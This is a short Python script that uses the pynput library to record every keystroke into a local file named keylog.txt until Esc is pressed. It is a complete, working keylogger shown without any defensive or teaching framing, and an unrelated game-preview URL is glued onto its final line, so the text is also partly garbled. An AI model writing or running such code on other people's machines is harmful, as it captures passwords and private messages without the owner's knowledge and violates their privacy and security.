import pynput
from pynput.keyboard import Key, Listener

def on_press(key):
    # Convert the key to string format
    key_str = str(key)

    # Remove quotes from the string
    key_str = key_str.replace("'", "")

    # Replace special keys with their names
    if key == Key.space:
        key_str = "space"
    elif key == Key.enter:
        key_str = "enter\n"
    elif key == Key.backspace:
        key_str = "backspace"
    elif key == Key.shift_l or key == Key.shift_r:
        key_str = "shift"
    elif key == Key.ctrl_l or key == Key.ctrl_r:
        key_str = "ctrl"
    elif key == Key.alt_l or key == Key.alt_r:
        key_str = "alt"

    # Write the key press to the log file
    with open("keylog.txt", "a") as f:
        f.write(key_str)

def on_release(key):
    # Exit the script when the 'esc' key is pressed
    if key == Key.esc:
        return False

with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()https://www.crazygames.com/preview/e0d62a1b-e59a-43ca-b708-48155967a516?gameBuildId=ba0366fe-626a-4e52-ae65-aef768810fe9&qaTool=true&role=developer
